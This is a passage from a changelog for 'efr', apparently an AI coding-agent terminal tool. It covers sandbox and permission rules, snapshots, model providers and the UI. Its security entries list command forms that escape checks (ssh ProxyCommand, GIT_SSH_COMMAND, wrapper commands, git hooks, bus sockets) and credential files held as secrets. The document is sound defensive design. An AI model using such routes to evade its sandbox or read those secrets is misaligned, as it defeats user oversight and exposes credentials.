  - the read forms of `nmcli` and `iwctl`, such as `nmcli device status`, as a request
    for the system bus. Changes such as `nmcli radio wifi off` always ask you;
  - `twine check` and the other `twine` forms that do not upload, which then get the
    network;
  - `git fetch`, `git pull` and `git push`. The reviewer sees every host behind a
    remote name. A remote of your project that did not change since the conversation
    started counts as named by you.
- In `auto`, a command that deletes or overwrites files in the project now runs at
  once when efr's snapshot holds every file that it can touch, such as
  `git reset --hard` or `: > file`. A delete or a move through `apply_patch` does the
  same. `shred`, `git clean -x`, `git reflog expire`, a file that the snapshot left
  out, content that is only staged, and a delete above the project still go to the
  reviewer or to you. A command that writes through a link, such as `: > link`, needs
  the file that the link names in the snapshot too. The new key
  `sandbox.ask_destructive = "always"` keeps the old behaviour. In `cautious` and
  `manual`, efr still asks you for each delete.
- With the proxy, a fetch from an ssh remote, `ssh`, `mosh` and `autossh` run outside
  the sandbox with your ssh keys, and only after a message of yours names the host
  (or the remote is your project's). A line that can send ssh to another host first
  or run a command on your machine, such as `ssh -J`, `ssh -F`,
  `ssh -o ProxyCommand=...`, `mosh --ssh`, `git -c core.sshCommand=...` or
  `GIT_SSH_COMMAND=...`, always asks you. A `git push` whose host efr cannot tell,
  such as `git --git-dir=... push`, a push after a `cd` or a push to a local path,
  also asks you.
- In `auto`, `rustup toolchain install`, `rustup install`, `rustup update`,
  `rustup target add`, `rustup component add` and `rustup self update` now run outside
  the sandbox. The reviewer decides a release channel such as `stable`, `nightly` or
  `1.90` (with a date and a target if you like) when a message of yours names
  `rustup`, the toolchain or the channel. A line that sets `RUSTUP_*` or `CARGO_HOME`,
  names a toolchain path or a custom toolchain, or runs `rustup toolchain link` asks
  you, because the install puts programs on your `PATH`. Before, they wrote into efr's
  private layer, and the toolchain was gone after the command.
- A write to efr's own programs, to `$XDG_RUNTIME_DIR/efr`, to `~/.local/state/efr`
  or to `~/.local/share/efr` is refused in every mode. Two places stay open:
  `$SCRATCH`, which the model writes freely, and efr's trash
  (`~/.local/share/efr/trash`), where the reviewer decides a write without a message
  that names it.
- In the input row of a followed turn, Ctrl+B no longer moves the cursor back: it
  moves the running shell call to the background (see Added). The Left arrow still
  moves the cursor back.
- `, resume` (with a blank after the `,`) now runs `,resume`, and does not send the
  prompt "resume". The same rule applies to `new`, `compact`, `context`, `away` and
  `shell`, and to `mode`, `model` and `effort` with at most one value that efr
  accepts. In sticky mode, a line of only one of these words runs that command too. A
  prompt with any other word stays a prompt.
- The command line now shows a pasted prompt of several lines as you pasted it, not as
  a quoted line (`say\ one$'\n'...`). History keeps the whole text, and Enter on it
  sends the same prompt again.
- efr now knows that `rsync`, `scp`, `sshfs` and `git` over ssh may ask for a
  password, also with a remote shell in `-e`, `RSYNC_RSH`, `GIT_SSH_COMMAND` or
  `core.sshCommand`. Such a call outside the sandbox runs past the model's timeout
  while you follow the turn, up to `shell.interactive_timeout_minutes`, whoever
  allowed it: you, the reviewer, a rule or full mode. Its question says that you may
  need to type your password. A question about a sandboxed command never says so.
- In `auto`, the model no longer hears that background processes stop when a command
  ends. It hears that it can start a job with `background: true`. `&`, `nohup` and
  `setsid` in a normal command still stop when the command ends.
- The shell tool tells the model to try what you asked first, and to call again with
  the narrowest `needs` after an access error. The note after a failed sandboxed
  command no longer lists what the sandbox cannot do.
- The auto rule of the system prompt is short: the model does what you ask, tries
  first, and lets efr decide. Older prompts of a conversation keep the old rule.
- `efr sandbox explain` says that the reviewer decides a named floor file. It adds
  `user only` only for a kind that only you approve, such as a synced write.
- The line of an action that leaves the sandbox names the command and the link path
  that you used, such as
  `changed ~/.config/hypr/x.conf (real file ~/dotfiles/hypr/x.conf)`, and shows no
  internal rule numbers. The line of a desktop command names its socket and what it
  does, such as `reviewer allowed: the Hyprland socket, to read its state or reload
  it`.
- A snapshot now keeps the exact bytes of each file, also when the project's
  `.gitattributes` asks git to change line ends or encodings. An older snapshot store
  takes one full snapshot to get there.
- efr no longer writes `~/.local/share/efr/file-backups/`. The snapshot store
  replaces it. efr deletes the old backups after `snapshot.max_age_days` days.
- The `+`/`-` counts of the turn line and of `efr diff` use a plain `-`, not the
  minus sign.
- `efr status` shows its times in your time zone, such as
  `started 2026-10-20 12:00:00 CEST (2h 0m ago)`.
- After a restart of efrd, `efr status` says
  `key sk-ant-...a1b2 not checked since efrd started` for a stored API key until the
  first request with the key gets an answer, because efrd keeps the refusals of a key
  in memory only.
- `efr config reload`, `efr config set`, `unset` and `edit` show the warnings of the
  reload, one dim line each: a `[model] name` of another company than
  `[model] provider`, an always rule that a floor now disables, and a bus filter that
  the reload turned off. Before, they went only to the log.
- The debug log is quieter after a turn and for unreadable files in a snapshot. A
  write to a client that closed its connection logs at `trace`. Files that git cannot
  read give one line for each project, with their count and the first path. A git
  that stops with a fatal error during a snapshot is now a warning.
- The daemon's log names the providers and the vt100 screen by their new module paths,
  because four small crates are now modules of other crates. A log line of the OpenAI
  provider has the target `efr_providers::openai::...` instead of
  `efr_provider_openai::...`. The same is true for the Anthropic provider
  (`efr_providers::anthropic`, before `efr_provider_anthropic`) and the vt100 screen
  (`efr_screen::vt100`, before `efr_screen_vt100`). If your `EFR_LOG` or the `log` key
  names an old target, change it.
- The README is now short: it shows how to install efr, a short example and the
  permission modes. The details moved to the pages of the docs site in `docs/`.
- Update `efr` and `efrd` together: an older `efr` cannot read the history of a full
  turn. They ship together in the packages.

### Fixed

- In `auto`, a Ctrl+C at the very start of an agent's command could be lost, and the
  command then ran to its end. Now the sandbox launcher always stops the command.
- `$SCRATCH` now works in the agent's commands. The model read that `$SCRATCH` was its
  own directory, but the hidden shell did not set the variable, so `cd "$SCRATCH"` did
  not move, and a `git clone` after it landed in your project. Now every command of the
  agent has `SCRATCH` set to the conversation's scratch directory: in the hidden shell,
  in the sandbox, in an approved exit and in a background job. Your own login shell
  does not change, and a `SCRATCH` that your startup files set does not reach the
  agent's commands. A sandboxed command that sets `SCRATCH` changes it for that
  command only.
- efr no longer sends an answer that may be a password into a sandboxed command. A
  sandboxed command could show a prompt that looked like a password prompt, and efr
  took your answer for it. Now efr stops such a command at once.
- A command that waited for a password in the hidden shell after its call timed out
  blocked every later call of the conversation for that call's timeout, with no word
  to you. Now the next call fails at once, the model names the command, and you can
  answer or stop it with `,shell`.
- An `ask` or `deny` rule for `git` in `[[permissions.rules]]` now matches when git's
  own options come before the subcommand, such as `git -C ~/p/app push origin HEAD` or
  `git -c push.default=current push`, in both forms (`--git-dir=x` and
  `--git-dir x`). Before, such a line ran with no question. An `allow` rule skips only
  the options that change nothing, such as `--no-pager`.
- An `ask` or `deny` rule in `[[permissions.rules]]` now also matches the command
  behind a wrapper, such as `env git push`, `nice -n 5 git push` or
  `timeout 60 git push`, and a program by its path, such as `/usr/bin/git push`.
  Before, such a line ran with no question. An `allow` rule still matches only the
  program itself. A rule that matches only through a wrapper, a path or git's own
  options never makes the effect less strict than an earlier rule, so `deny` for
  `nice` and then `ask` for `git push` still denies `nice git push`.
- In `auto`, an approved desktop command (`hyprctl`, `swaymsg`, `wlr-randr`,
  `xrandr`, `niri msg`, `i3-msg`) now reaches the compositor socket of your
  terminal's session. The call gets that one socket and the one variable that names
  it, such as `HYPRLAND_INSTANCE_SIGNATURE`. It never gets Hyprland's event socket or
  its log. The socket must have the place and the name of that desktop's socket, such
  as `wayland-1`, so a variable cannot name another socket of yours, such as the
  session bus. When efr finds no such socket, the model reads "efr found no Hyprland
  session in the terminal of this prompt". An X server that needs an X cookie is
  refused for now, also when only your terminal has `$XAUTHORITY`.
- `systemctl --user` in a sandboxed command with the session bus now uses that bus.
  Before, systemd 262 looked only for its private socket, and the command failed, also
  after you allowed the whole session bus. A script that runs `systemctl --user`
  itself still fails.
- After you say no, the model does not ask again for the same action in that turn.
- The model no longer answers a prompt that you cancelled. This also holds for a turn
  that efr stopped before this version. The first request of such a conversation
  then misses the prompt cache once.
- After `efr logout anthropic` or `efr logout openai-api`, a prompt says that no key
  is stored and how to log in. Before, a model list fetch that started before the
  logout could end after it, and the prompt then said that the provider rejected the
  old key.
- A prompt that waited in the queue while a config reload made `[model] name` a model
  of another company than `[model] provider` now fails with the same error as a new
  prompt, which names the cause and the fix. Before, it failed with a general error.
- The warning about a `[model] name` of another company shows once in the log.
  Before, each reload of the same file wrote it again, also a start that reloaded
  once.
- `efr history` prints the partial answer of an interrupted turn once. Before, it
  printed it twice.
- A project that efr reaches through a symbolic link, such as `~/p` as a link to
  `/data/p`, now has one plan lock. Before, a sandboxed call that named the project
  through the link and a file write that named it directly did not wait for each
  other, so the write could change the project while efr prepared the call.
- A line that holds a command that must run outside the sandbox and other commands is
  now refused with
  `refused: a command that must run outside the sandbox must run alone`. Before, the
  refusal said "an approved command", also when you did not approve anything.
- When a sandboxed command still runs at the end of its call, the end of the screen
  that the model reads no longer holds efr's own line of the hidden shell, such as
  `[[ "${functions[_efr_hs_sbx]-}..." ]] && \_efr_hs_sbx <id>`. It holds the
  command's output.

### Security

- Before an approved outside `git push`, `git fetch`, `git pull`, `git send-email`,
  or a `gh` command that runs git, efr checks the repository's git code and that of
  its submodules: hooks, `core.sshCommand`, transport URLs and the other settings that
  run programs, and the programs that they run. When a sandboxed command can write one
  of them, or efr could not check them, only you can approve, and the question names
  the file. efr checks again right before the command runs. git options that choose
  the code that git runs (`-c`, `--exec-path`, `--receive-pack`, `--upload-pack` and
  others) also ask only you, and so does a git or gh line that sets a `GIT_*`,
  `SSH_*`, `HOME`, `XDG_CONFIG_HOME` or `PATH` variable. `efr history --verbose` shows
  the parts that a sandboxed command can write, with no user name or password of a
  URL.
- `npm publish` (also with pnpm, yarn and bun), `cargo publish` (also with
  `--no-verify`), `cargo yank` and `cargo owner` ask only you. The question says what
  they run: the project's `prepublishOnly` and `prepack` scripts, the build of the
  crate, or `.cargo/config.toml`, which can name a credential program.
- The exits of `auto` and the delete guard of full mode now read git's
  `--config-env`, `--attr-source` and `--shallow-file` with their value as a separate
  word. Before, `git --attr-source HEAD push` was no upload exit.
- A question for a line that runs `sudo` or another program as another user now takes
  an answer only from your own machine, never from a phone, also in `manual` and
  `cautious`. A phone that tries gets the text `only the user's own machine answers a
  privilege exit, a delete that full mode guards, or a background job`.
- A process below a hidden shell or a job that declares itself a phone now gets the
  read scope only. Before, it could approve exits.
- A process that a background job outside the sandbox left behind cannot approve
  efr's questions or change its settings, also after it left the job's session and
  lost its launcher: under the systemd unit, every process in efrd's own cgroup but
  efrd gets only the `read` scope on efr's socket.
- A socket grant never binds the system bus, the session bus, a service manager's
  socket (such as `systemd/private`), a container engine's socket or a desktop socket,
  also through a link. Before, one approved socket exit for a link to the session bus
  could reach it. Such a command now fails to start, and the sandbox says why.
- In `auto`, the socket of a service manager, such as
  `$XDG_RUNTIME_DIR/systemd/private`, is a privilege exit that only you approve, as a
  container engine's socket is: a command with it could start a unit outside the
  sandbox.
- `~/.local/share/dbus-1` is now a floor: a sandboxed command cannot write it, and a
  write there asks you. The bus starts the program of a service file there outside the
  sandbox when a client calls its name.
- The git guard now also checks the git dirs below a dir that an approved write
  opened, also through a link, and the git dir of a repository when the write opened a
  dir in it, such as `.git/hooks`. Before, a command that you allowed to write to a
  repository that is not a project could plant git hooks there.
- The hooks and config of a git submodule (`.git/modules/<name>`, also a name with `/`
  such as `vendor/foo`, and a submodule of a submodule) stay read-only in the sandbox,
  as the project's own do. Before, only the first level below `.git/modules` was
  read-only. A relative `core.hooksPath` of a submodule is now read-only in the
  submodule's own dir. After each command, the git guard also checks these
  submodules, the git dir that a `.git` file names, and the include files and the
  `core.hooksPath` dir that the config of each checked repository names.
- A program whose modification time (mtime) a command set back still counts as
  changed in the turn: efr also reads its change time (ctime). A program that a
  background job of the conversation wrote since the previous turn started counts as
  changed too.
- efr now also treats `~/.config/git/credentials`, `~/.config/npm/npmrc`,
  `~/.config/pnpm/rc`, `~/.config/pypoetry/auth.toml` and
  `~/.config/composer/auth.json`, and hub's `~/.config/hub`, Copilot's
  `~/.config/github-copilot` and Git Credential Manager's `~/.gcm`, as secrets, as it
  treats `~/.git-credentials` and `~/.npmrc`. No mode reads them. The sandbox also
  hides `~/.config/glab-cli`, `~/.yarnrc.yml`, `~/.yarnrc`, `~/.bunfig.toml`,
  `~/.config/pip/pip.conf` and `~/.pip/pip.conf`, because they can hold a token. In
  `auto`, `read_file` of one of them asks you.
- A sandboxed command no longer gets `GIT_CONFIG_PARAMETERS`, `GIT_CONFIG_COUNT`,
  `GIT_CONFIG_KEY_*` or `GIT_CONFIG_VALUE_*`, which can give git a token or a
  credential helper. It also no longer gets a name that ends in `_AUTH`, such as
  `npm_config__auth`, or a variable whose value is a URL with a password, such as
  `PIP_INDEX_URL=https://user:token@...`, unless `sandbox.env_keep` keeps it.
- efr redacts more kinds of tokens from the last command and the recent commands that
  go to the model: AWS, Slack, GitLab, Google, npm, Hugging Face and PyPI keys, JSON
  web tokens, and long random words of upper and lower case letters and digits. Git
  ids, sha256 sums and paths stay. A key of only lower case hex stays visible.
- efr now uses rustls 0.23.46 for its connections to the provider. This version fixes
  four advisories of rustls 0.23.45 (RUSTSEC-2026-0346 to RUSTSEC-2026-0349).
- efr now uses rustls-webpki 0.103.16, which rustls uses to check certificates. This
  version fixes the advisory RUSTSEC-2026-0382 of rustls-webpki 0.103.15.

## [0.0.3] - 2026-10-09

### Added

- Model calls to OpenAI can go over a WebSocket, which cuts the time to the first
  token. Each conversation keeps one connection open between the calls of a turn and
  between turns, and closes it after 10 minutes without a call. Before a call on a
  connection that had no call for 30 seconds, efr sends a ping. When the connection
  died during a sleep of the computer or a change of network, the call goes over HTTP
  after at most 5 seconds. While the connection holds the previous answer, a call
  sends only its new input. A call that the server did not take on the WebSocket goes
  over HTTP. An error answer on the WebSocket, such as a rate limit or a context
  overflow, fails the call as it does over HTTP, without a second request. A call
  whose request went out and whose connection then broke or went silent fails as on
  HTTP and does not go out again, because the model may already run. When you
  interrupt a turn, efr stops the answer on the connection and keeps the connection
  for the next call. The new key `[openai] websocket` chooses the transport: `auto`
  (the default) uses a WebSocket for each model that the model catalog marks with
  `prefer_websockets` and HTTP for the other models, so a new catalog from the backend
  changes the choice from the next call. `on` uses it for every model, and `off` uses
  HTTP only. The key needs a restart of efrd. The debug log shows the time to the
  first event of each call with its transport (`phase=provider_accepted` and
  `phase=provider_first_event`), so you can compare the two.
- The model edits files with a new `apply_patch` tool. One patch adds, changes,
  deletes or moves one or more files, and it changes all of them or none: when a part
  does not match, the model gets the nearest lines of the file and no file changes.
  When you interrupt the turn while the patch writes, efr puts every file back.
  The call shows the diff of each file. A change or a new file in the turn's project
  or in `$SCRATCH` needs no approval, as for `write_file`. A delete or a move always
  asks, also in `auto`, because undo cannot bring the file back yet. The question
  shows the diff of every file and marks each delete and move. The models that take
  freeform tools get the tool with its grammar. When you change to a model that does
  not take freeform tools, the earlier calls go to it in the form that it takes. The
  system prompt tells the model to use it, and not `sed -i` or a whole-file write,
  for an edit.
- `efr` shows an `apply_patch` call by its files, such as `apply_patch src/a.rs +3 −1,
  new notes.md +2, delete old.rs`, and never the text of the patch. After the call,
  each file gets its own diff block with a row that names it, and
  `render.diff_lines` applies to each file. The approval of a patch shows the diff of
  every file, and marks a delete or a move in the warning colour. A file outside the
  project, `$SCRATCH` and your home keeps its absolute path, such as `/etc/hosts`.
  While the model writes the patch, the status row shows `preparing apply_patch,
  3.2 KB`.
- An input row below a running turn, in the terminal that follows it. Type there while
  the turn runs: Enter steers the turn, Tab queues the text as a prompt behind it, Esc
  interrupts it and Alt+Up takes back the newest prompt that you queued there. The row
  edits like a shell line (arrows, Home, End, Ctrl+A/E/U/W/K, Alt+B/F), Ctrl+J adds a
  newline, and a paste keeps its newlines. Keys that you type while the prompt goes
  out land in the row too. An approval takes only the keys that you type after it
  shows: keys typed before it and the rest of a paste stay in the row. While the
  output of a command ends with a password prompt, the row hides, and what you type
  never goes to the model as a steer. A complete output line that only names a
  password, as `grep password` prints, does not hide the row.
  `render.turn_input = false` turns the row off.
- Steers that the model did not read yet show above the status row as `↳ steer:`, and
  prompts that you queued as `↳ queued:`. When a model call reads a steer, it moves
  into the reply as your message. A steer that comes too late for its turn waits in
  the queue instead.
- `efr` follows each prompt that you queue from the input row after the turn before
  it, and ends after the last one. Esc sends the steers that the model did not read as
  a new prompt, and puts the prompts that you queued back into the row, so nothing
  runs that you did not see. Esc stops the turn also when the queue is full or when
  the settings of your terminal do not work now: the steers then go with the settings
  of the stopped turn. Ctrl+C clears the row; on an empty row it interrupts the
  turn and also takes back the prompts that you queued there and the steers that the
  model did not read. A prompt that still waits behind another turn is taken back
  instead, by Esc and by Ctrl+C. When efrd does not answer Ctrl+C in time, or the
  connection ends, all of that text goes back to your shell with a note, so no text
  is lost.
- Text that is still in the input row when `efr` ends goes back to your zsh command
  line as `, <text>`, so you can edit it and send it again. Without the zsh plugin,
  `efr` shows it as one muted line. Each `efr` run gets a file of its own, so the
  texts of two runs before the next prompt both come back, also from a pipeline or
  after you source the plugin again. A new shell removes only the files of gone
  shells in its own pid namespace, so a shell in a container (distrobox, toolbox)
  keeps its text.
- When efrd restarts while `efr` follows a turn with the input row, `efr` connects
  again. Prompts that you queued and steers that the model did not read come back to
  your command line when the restart cancelled them. A steer or a prompt whose answer
  the restart lost is not sent twice. When efrd does not come back, they come back
  too. SIGTERM and SIGHUP end `efr` at once also while it connects again.
- The diff of each file write shows in its call block, in the diff colours: the first
  `render.diff_lines` lines (default 20), then a muted `… N more lines`. This works in
  every directory.
- A shell call that changed files gets one muted row under its result, such as
  `changed src/a.rs +3 −1 · deleted old.rs · new notes.md (+2 more)`. A turn that
  changed files gets a muted line such as `3 files changed, +24 −7` before its end.
  This works in registered projects (git or not) and in `$SCRATCH`. The row and the
  line show what changed while the call or the turn ran, also a file that another
  conversation or your editor saved at the same time.
- `efr diff` prints what a turn changed: by default the last turn of this terminal's
  conversation, `--turn <id>` for another, `--stat` for the list of files. In a pipe it
  writes the plain diff. An ignored file such as `.env` shows in the list, but its
  content stays out of the diff.
- efr's own snapshot store: one bare git repository per registered project or
  `$SCRATCH` below the data directory. It never writes the project's `.git` or index.
  The `[snapshot]` table sets it (`snapshot.enabled`, size limits, `keep_turns`,
  `max_age_days`).
- efrd has the parts that the input row of a turn needs. A steer that comes too late
  for the running turn can become a queued prompt (`turn.steer` with `if_late`). You
  can take back a prompt that waits in the queue before it starts (`prompt.withdraw`).
  An interrupt can take back the queued prompts of one terminal and send its unread
  steers again as one new prompt, which runs next with the settings of that terminal.
  An interrupt can also take back unread steers, so that no model call reads them
  (`steering_withdrawn`). efrd records when a model call reads a steer
  (`steering_delivered`). `efr history` shows a prompt that you took back as
  `withdrawn before it ran`, and steers that you took back as `took back a steer that
  the model did not read`.
- efrd sends the conversation id as the prompt cache key of every model request, and
  on the subscription also as the `session-id` header, as Codex does. The requests of
  one conversation then go to the same prompt cache.
- `turn_completed`, `turn_failed` and `turn_interrupted` say how full the model's
  context is (`context`: the tokens, the point where efrd compacts and the window).
  Their `usage` also gives the cached input tokens, the reasoning tokens and the
  context of the last model call (`context_tokens`). A client that follows a turn gets
  a `context` draft before and after each model call.
- An entry of `[openai] models` can be a table that gives the model's limits:
  `{ id = "gpt-next", context_window = 400000, max_output_tokens = 128000 }`. An
  entry can also name a built-in model to change its limits. `models.list` shows the
  context window of each model that efr knows. On an API key, a model's own output
  limit wins over `[model] max_output_tokens`.
- efr compacts the context of a conversation before it fills the model's window. When
  a request reaches `[compaction] auto_at` percent of the window (76 by default),
  efrd first gives old tool outputs a short stub, when that frees at least 20000
  tokens. When that is not enough, the conversation's own model writes a summary with
  fixed sections: the task and its state, the decisions, the important details, the
  files and places, the open work and the next step, the directories and the shell,
  and the open system tasks. The next requests send a fresh block that efrd reads from
  disk (your directory, the hidden shell's directory and its jobs, the git status and
  the `AGENTS.md` files from the project root down), the summary, and the newest
  messages word for word, about 20000 tokens. The turn goes on after the compaction.
  `[compaction] auto = false` turns it off. All events stay in the log. The history
  keeps every earlier turn that the model's window can hold, so the compaction makes
  room, not a limit of turns or bytes. A summary that the model cuts off at its output
  limit never replaces the history. When the history does not fit in the summary
  request, its oldest messages go, and the summary, the compaction's line and the log
  say how many.
- `efr` shows how full the model's context is. The status row of a running turn, and
  the line of a running command, end with `ctx 43%`, and the end-of-turn line reads
  `done in 42s, ctx 43% (89k/206k), 1.1k out`. 100% is the point where efr compacts
  the context. The field is green below 50%, yellow from 50% and red from 90%, in the
  colours of your theme. While efr compacts the context, the status row says
  `compacting context`. Each compaction leaves one dim line, such as `context
  compacted (auto): 231k -> 24k tokens, kept 3 turns, summary 3.2k`, or a line that
  says that the context is full and what to do. `efr history` shows the same line at
  the place of each compaction, and `--verbose` adds the summary. A client that
  attaches while a turn runs shows the field at once.
- `efr compact [focus]` and `,compact [focus]` compact the context of a conversation
  now, between turns: efr writes a summary of the earlier turns and keeps the newest
  turns word for word. The focus says what the summary must keep. It starts no turn,
  and a prompt that you send meanwhile waits for it. While a turn runs, efr refuses
  it. A retry of the same command waits for the compaction that runs. The plugin
  hands the focus to `efr` in its environment, as it does a prompt.
- efr knows the current OpenAI models (gpt-6.1-sol first) with their windows and
  efforts, from a table built into efr. efrd also asks the ChatGPT backend for its
  model list in the background, at start, after `efr login openai` and then every
  hour, with efr's own version. Today the backend lists its models only for Codex
  versions, so the built-in table stays in use. A prompt never waits for this
  request. When the backend sends a list that efr can use, it applies from the next
  turn on, and efrd keeps it in its state directory
  (`~/.local/state/efr/model_catalog.json` by default) for a start without network.
  Models that the backend hides, or whose tools efr cannot send, are not offered.
- `efr models` shows the context window of each model and the largest window that
  `[openai] models` can set, such as `gpt-6.1-sol  272k (up to 872k)`, and a last line
  that says where the list came from: `models: from the backend, fetched 5m ago`,
  `from the cache, fetched 2h 5m ago` or `built into efr`. `efr status` shows the same
  as its `models` line.
- A `context_window` in `[openai] models` can raise or lower the window of a model of
  the list, up to its largest window. Above that, efrd uses the largest window and
  warns once in its log, and `efr config check` adds a note.
- The token counts of a turn on the protocol now include the input tokens that the
  provider wrote to its prompt cache: `cache_write_tokens`, and
  `cache_write_1h_tokens` for the part that it keeps for an hour. efr reads OpenAI's
  count of cache writes. Like `cached_input_tokens`, both are parts of
  `input_tokens`.
- The end-of-turn line shows the part of the turn's input that the provider's prompt
  cache served, such as `done in 42s, ctx 43% (89k/207k), 1.1k out, cache 91%`. A
  cache write counts as a miss. The line shows it only when the turn's input is 2048
  tokens or more, because a smaller input never makes a cache entry.
- Claude models with an Anthropic API key, provider `anthropic-api`. Log in with
  `efr login anthropic`, set `[model] provider = "anthropic-api"` and restart efrd.
  efrd streams Anthropic's Messages API, sends the signed thinking of each answer back
  unchanged, and sends an effort to each model that takes one: `medium` unless you
  set another. A new `[anthropic]` table has `base_url`, `models`, `cache_ttl` and
  `workspace_id` (for a key that is not scoped to one workspace). `cache_ttl = "auto"`, the default, keeps
  everything in the prompt cache for an hour, because an entry for one hour cannot
  build on an entry for five minutes; `5m` keeps everything for five minutes.
- The debug log of efrd gives each model call the time since the start of the
  conversation's call before, as `gap_ms`. Each request to Claude also writes one line
  with its prompt cache markers and their times, such as `cache_ttl=auto
  markers=S1h,A1h,P1h,T1h`. With the token counts of the turns, these lines show which
  `[anthropic] cache_ttl` costs less.
- efr has no built-in list of Claude models. The models, their windows, their output
  limits and their efforts come from the API's model list, which efrd fetches at
  start, after a login and every hour, and keeps in `anthropic_model_catalog.json` in
  its state directory. Until efrd has a list, a prompt waits for one fetch. The
  default model is `claude-opus-5-5`. Without a key, a turn fails and says to log in.
- `efr models` and `efr status` name the provider of the model list, such as
  `models: anthropic-api, from the backend, fetched 5m ago`, and say when efrd has no
  list yet. `efr config check` also notes a window of `[anthropic] models` above the
  largest window of its model.
- A new `edit` tool for Claude models. It replaces the exact text `old_string` of one
  file with `new_string`, once, or at every match with `replace_all`. When the text
  occurs more than once without `replace_all`, or does not occur, no file changes and
  the model gets the count or the nearest lines of the file. In a file with Windows
  line ends, the model's line breaks match them. A request offers a model either
  `apply_patch` (OpenAI models) or `edit` (Claude models), never both, and a call of
  the other one does not run. An edit needs approval where a `write_file` of the same
  file does. The question shows the diff of the file, and `efr` shows the call as
  `edit <path>`.
- Logins with an API key: `efr login openai-api` and `efr login anthropic` (also
  `anthropic-api`). efr reads the key at a prompt that does not show it when stdin is
  a terminal, else from stdin, or with `--from-env` from `OPENAI_API_KEY` or
  `ANTHROPIC_API_KEY` of your shell. It never takes the key as an argument. efrd
  checks the key with one request that runs no model, `--no-check` skips the check,
  and then efrd keeps the key in its `secrets/` directory. A login does not change
  the provider of new conversations: efr says how to set `[model] provider` and that
  efrd needs a restart.
- `efr logout <provider>` forgets the login of `openai`, `openai-api` or `anthropic`.
  A key stays valid at its provider; efr says where to revoke it.
- `efr status` lists every provider (`openai-subscription`, `openai-api` and
  `anthropic-api`), shows the start and the last four characters of each stored key,
  such as `sk-ant-...a1b2`, and marks the provider of new conversations with
  `(active)`. Its line about a missing login names the login of that provider.
- `efr logout` of the provider of new conversations warns on stderr: the provider
  stays in `[model] provider`, so its turns fail until you log in again. A logout
  records `logout_completed` in the event log, with the provider and nothing of the
  key. The answer of `admin.logout` has a new `active` member.
- `efr status` shows when a provider refused its stored API key, such as `key
  sk-ant-...a1b2 refused at 2026-10-09T12:03:00Z (5m 0s ago)`, after a 401 on a model
  call or on the fetch of the model list. The mark goes away when a request of the
  same kind with the key works again, or after a new login or a logout. After a model
  call that worked, a refused fetch of the model list does not show, so a key whose
  scopes allow one endpoint and not the other does not flip the mark each hour. For
  the active provider, a line
  on stderr says that its turns fail and how to log in. A provider in the answer of
  `admin.status` has a new `key_refused_at` member.
- After `efr login openai-api` and after `efr config set model.provider openai-api`,
  one line says that OpenAI bills the API key per token, apart from a ChatGPT plan.
- A `[model] name` of another company than `[model] provider`, such as `gpt-5.5` with
  `anthropic-api`: `efr config check` warns about it with the fix, efrd logs a
  warning at start and after each reload, and a prompt that names no model of its own
  fails at once with the cause and the fix (set `[model] name` to a model of the
  provider, or remove it). An id in the config's list of models of the provider's
  company is not of another company.
- When efrd has no list of Claude models at the start of a turn, the prompt now fails
  with the cause instead of a turn that says that the provider does not serve the
  model. Without a stored key, it says `log in with efr login anthropic`. After a
  failed fetch, it says `efr could not fetch Claude's model list` and why, such as the
  API's message for a refused key. A model whose output limit the config gives still
  runs without a list.
- New keys `[openai] organization` and `[openai] project`, sent as the
  `OpenAI-Organization` and `OpenAI-Project` headers of every request with an API
  key. Both need a restart of efrd.
- A new page, `docs/providers.md`, tells how to log in with an API key, how to change
  the provider, which settings the Claude models have (`[anthropic] cache_ttl` and what
  `auto` does, the workspace id, a smaller window), and what makes the prompt cache
  miss.
- Do not put an API key in the environment of the efrd service: efrd does not read
  it, and it gives its environment to the hidden shells, where a command of the agent
  can read it outside the `auto` sandbox. `docs/providers.md` says more.

### Changed

- Each request to the model now starts with the request before it and its answer, so
  the provider's prompt cache reads the earlier turns again and a long conversation
  costs less. The prompts of earlier turns keep their `<live_state>` block, and the
  system prompt tells the model that only the newest block is current. efr keeps the
  exact messages of every turn since the last summary, not of the newest 50 turns
  only, and a conversation of more than 4096 events no longer leaves out its oldest
  turns. Before, each turn changed the prompt of the turn before it, and from the 51st
  turn on each turn also changed the oldest turn.
- When the history would leave out a turn, such as after a change to a model with a
  smaller window, the turn compacts first, also below `[compaction] auto_at`. Before,
  the history left out one more turn at each turn.
- The fresh context block of a compaction (your directories, the git status and the
  `AGENTS.md` files) is now part of its record, and `conversation_compacted` carries
  it as `fresh`. After a restart of efrd, a request sends the same block. Before, the
  next turn read the files again.
- The default system prompt tells the model to change files with the edit tool that
  it has, `apply_patch` or `edit`, not with `apply_patch` only.
- With an OpenAI API key, efrd asks the API for the ids of the models that the key
  can use, at start, after a login and every hour, and offers only those models of
  its built-in list. The efforts are the API's: no model offers `ultra`, and
  `medium` is the default effort of every model.
- An OpenAI answer of 429 for a used-up quota or a spend limit, such as
  `insufficient_quota`, now fails the turn at once. Before, efr sent the same request
  up to three more times.
- With an OpenAI API key (`openai-api`), a key that the server refuses now fails the
  turn at once, and the error shows the server's reason, such as an expired key or a
  missing scope. Before, efr sent the same key a second time and showed no reason.
- The default model is now the first model of the backend's list (gpt-6.1-sol today),
  not gpt-5.5, which the backend lists as its legacy model. `[model] name` still wins.
  The first id of `[openai] models` no longer picks the default model. The window,
  the efforts, the default effort and the tool form of each model come from the
  backend's list too. With an API key, the built-in list stands in, so a model that
  it does not hold needs an entry in `[openai] models`.
- When efrd cannot fetch the model list, it tries again after 15 seconds, then after
  30 seconds, 1 minute and 2 minutes, then every 5 minutes. A good fetch starts the
  waits over. Before, it waited 5 minutes each time, so after a start before the
  network was up, the list came late.

- A long command no longer leaves a short first word alone in its row (`cp \`). A row
  breaks at a space only when it is at least half full; else it breaks inside the word
  with `↩`.
- The hint of an empty input row starts one column after the cursor. Before, a block
  cursor stood on the first letter of the hint and seemed to cover it. efr does not
  change the cursor shape.
- The note `interrupted to send your message` now comes after the call that Esc
  stopped and after the end of the interrupted turn. Before, it came above the
  stopped call.
- `efr history` shows the lines of each turn together, and the turns in the order
  that they started. Before, it showed the events in the order that they came, so a
  prompt that you queued or sent again with Esc showed in the middle of the turn
  before it. A prompt that you took back shows where it was in the queue, with the
  note `withdrawn before it ran`.
- A call in `auto` costs less in a project with nested git repositories. The surface
  guard runs git only for a git config that changed since the last call, reads no
  `*.sample` hook, and lists directories faster. In a copy of efr's own repository, the
  guard went from 15 ms to 6 ms per call.
- When the model refuses a request as too large for its context window, efrd never
  sends that request again as a retry. It compacts the context once and sends the
  request again. Before each model call, efrd estimates the size of the request, and
  it never sends a request above 95% of the window. When the model refuses the request
  again, when auto compaction is off, or when the request stays above the cap, the turn
